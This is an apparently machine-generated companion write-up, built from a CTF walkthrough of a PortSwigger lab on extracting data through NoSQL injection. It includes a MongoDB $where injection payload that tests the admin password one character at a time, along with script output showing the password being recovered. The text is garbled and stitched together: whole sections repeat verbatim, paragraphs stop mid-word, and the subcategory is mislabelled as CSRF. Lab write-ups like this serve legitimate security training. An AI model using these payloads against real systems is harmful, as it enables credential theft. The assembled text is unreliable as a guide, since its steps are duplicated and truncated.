# Exploiting NoSQL injection to extract data

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E38B079A411972D0`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/NoSQL-Injection/NoSQLi-3/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/NoSQL-Injection/NoSQLi-3/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `csrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting NoSQL injection to extract data! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting NoSQL injection to extract data! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Exploiting NoSQL injection to extract data and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

python, file

## Phases

### enumeration: Enumeration

Home page: In here, we can view and purchase some products. Login as user wiener: In the profile page, it'll import a JavaScript file called userRole.js at /resources/js/: userRole.js: When the GET parameter id is provided in the /my-account endpoint, it'll send a GET request to /user/lookup?user=. Hmm... I wonder if this endpoint's id GET parameter is vulnerable to NoSQL injection... Now, what if I insert a single quote (') or a double quote (") character? If we provide a single quote character

```javascript
const appendFromUser = (user) => {
    const email = user.email;
    if (email) {
        document.querySelector("#user-details #user-email").textContent = email;
    }

    const role = user.role;
    if (role) {
        document.querySelector("#user-details #username").textContent += ` (role: ${role})`;
    }
};

const appendUserDetails = () => {
    const url = new URL(location);

    fetch(`//${url.host}/user/lookup?user=${encodeURIComponent(url.searchParams.get('id'))}`)
        .then(res => res.json())
        .then(appendFromUser);
};

appendUserDetails();
```

**Expected:** [...]

    
        Your username is: wiener
        Your email is: 
        
    
    
        Email
        
        
         Update email 
    

[...]

### exploitation: Exploitation

Exploiting syntax injection to extract data: In many NoSQL databases, some query operators or functions can run limited JavaScript code, such as MongoDB's $where operator and mapReduce() function. This means that, if a vulnerable application uses these operators or functions, the database may evaluate the JavaScript as part of the query. You may therefore be able to use JavaScript functions to extract data from the database. Exfiltrating data in MongoDB: Consider a vulnerable application that al

Documented artifact:
https://insecure-website.com/user/lookup?username=admin

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Portswigger-Labs/NoSQL-Injection/NoSQLi-3)-[2023.10.09|16:01:18(HKT)]
└> python3 extract_data.py
[*] Fetching the CSRF token...
[+] Fetched the CSRF token: <REDACTED_SECRET>
[+] Session cookie: zRZ9yAEKQidKlpEOnFofw8wN2yPe4p7c
[*] Logging in to the web application...
[+] Login successfully!
[*] Extracting administrator's password...
[+] Found correct character "w". Current password: w
[+] Found correct character "n". Current password: wn
[+] Found correct character "o". Current password: wno
[+] Found correct character "u". Current password: wnou
[+] Found correct character "q". Current password: <REDACTED_SECRET>
[+] Found correct character "v". Current password: <REDACTED_SECRET>
[+] Found correct character "n". Current password: <REDACTED_SECRET>
[+] Found correct character "u". Current password: <REDACTED_SECRET>
[-] Looped all possible characters, no luck. Maybe we found all the password characters?
[*] Password: <REDACTED_SECRET>

### exploitation: Exploitation (command 2)

Exploiting syntax injection to extract data: In many NoSQL databases, some query operators or functions can run limited JavaScript code, such as MongoDB's $where operator and mapReduce() function. This means that, if a vulnerable application uses these operators or functions, the database may evaluate the JavaScript as part of the query. You may therefore be able to use JavaScript functions to extract data from the database. Exfiltrating data in MongoDB: Consider a vulnerable application that al

Documented artifact:
{
    "$where": "this.username == 'admin'"
}

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Portswigger-Labs/NoSQL-Injection/NoSQLi-3)-[2023.10.09|16:01:18(HKT)]
└> python3 extract_data.py
[*] Fetching the CSRF token...
[+] Fetched the CSRF token: <REDACTED_SECRET>
[+] Session cookie: zRZ9yAEKQidKlpEOnFofw8wN2yPe4p7c
[*] Logging in to the web application...
[+] Login successfully!
[*] Extracting administrator's password...
[+] Found correct character "w". Current password: w
[+] Found correct character "n". Current password: wn
[+] Found correct character "o". Current password: wno
[+] Found correct character "u". Current password: wnou
[+] Found correct character "q". Current password: <REDACTED_SECRET>
[+] Found correct character "v". Current password: <REDACTED_SECRET>
[+] Found correct character "n". Current password: <REDACTED_SECRET>
[+] Found correct character "u". Current password: <REDACTED_SECRET>
[-] Looped all possible characters, no luck. Maybe we found all the password characters?
[*] Password: <REDACTED_SECRET>

### exploitation: Exploitation (command 3)

Exploiting syntax injection to extract data: In many NoSQL databases, some query operators or functions can run limited JavaScript code, such as MongoDB's $where operator and mapReduce() function. This means that, if a vulnerable application uses these operators or functions, the database may evaluate the JavaScript as part of the query. You may therefore be able to use JavaScript functions to extract data from the database. Exfiltrating data in MongoDB: Consider a vulnerable application that al

```javascript
admin' && this.password[0] == 'a' || 'a'=='b
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Portswigger-Labs/NoSQL-Injection/NoSQLi-3)-[2023.10.09|16:01:18(HKT)]
└> python3 extract_data.py
[*] Fetching the CSRF token...
[+] Fetched the CSRF token: <REDACTED_SECRET>
[+] Session cookie: zRZ9yAEKQidKlpEOnFofw8wN2yPe4p7c
[*] Logging in to the web application...
[+] Login successfully!
[*] Extracting administrator's password...
[+] Found correct character "w". Current password: w
[+] Found correct character "n". Current password: wn
[+] Found correct character "o". Current password: wno
[+] Found correct character "u". Current password: wnou
[+] Found correct character "q". Current password: <REDACTED_SECRET>
[+] Found correct character "v". Current password: <REDACTED_SECRET>
[+] Found correct character "n". Current password: <REDACTED_SECRET>
[+] Found correct character "u". Current password: <REDACTED_SECRET>
[-] Looped all possible characters, no luck. Maybe we found all the password characters?
[*] Password: <REDACTED_SECRET>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/NoSQL-Injection/NoSQLi-3/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/NoSQL-Injection/NoSQLi-3/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
